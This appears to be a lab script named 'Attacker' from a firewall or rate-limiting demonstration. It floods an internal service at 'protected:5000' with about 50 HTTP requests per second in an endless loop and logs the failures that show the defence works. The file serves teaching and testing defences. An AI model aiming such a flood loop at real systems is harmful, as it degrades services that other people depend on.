# Attacker: performs a flood (DoS) attack on the protected app
# by sending about 50 requests per second.
import time              # for waiting
import urllib.request    # for sending web requests (built into Python)

# The target: the protected app, reached through its Service name
TARGET = "http://protected:5000/"

# Wait 10 seconds before attacking, to give time to watch the logs
print("Attacker starting in 10 seconds...", flush=True)
time.sleep(10)

count = 0   # how many requests have been sent

# Attack forever
while True:
    try:
        # Send one request to the protected app
        urllib.request.urlopen(TARGET, timeout=2).read()
        count += 1
        # Every 50 requests, print progress
        if count % 50 == 0:
            print(f"Sent {count} requests to {TARGET}", flush=True)
    except Exception as error:
        # If a request fails (for example, blocked by the firewall),
        # print it and keep going. This proves the attack was stopped.
        print(f"Request failed: {error}", flush=True)
        time.sleep(1)
    # Wait 0.02 seconds between requests = about 50 requests per second
    time.sleep(0.02)
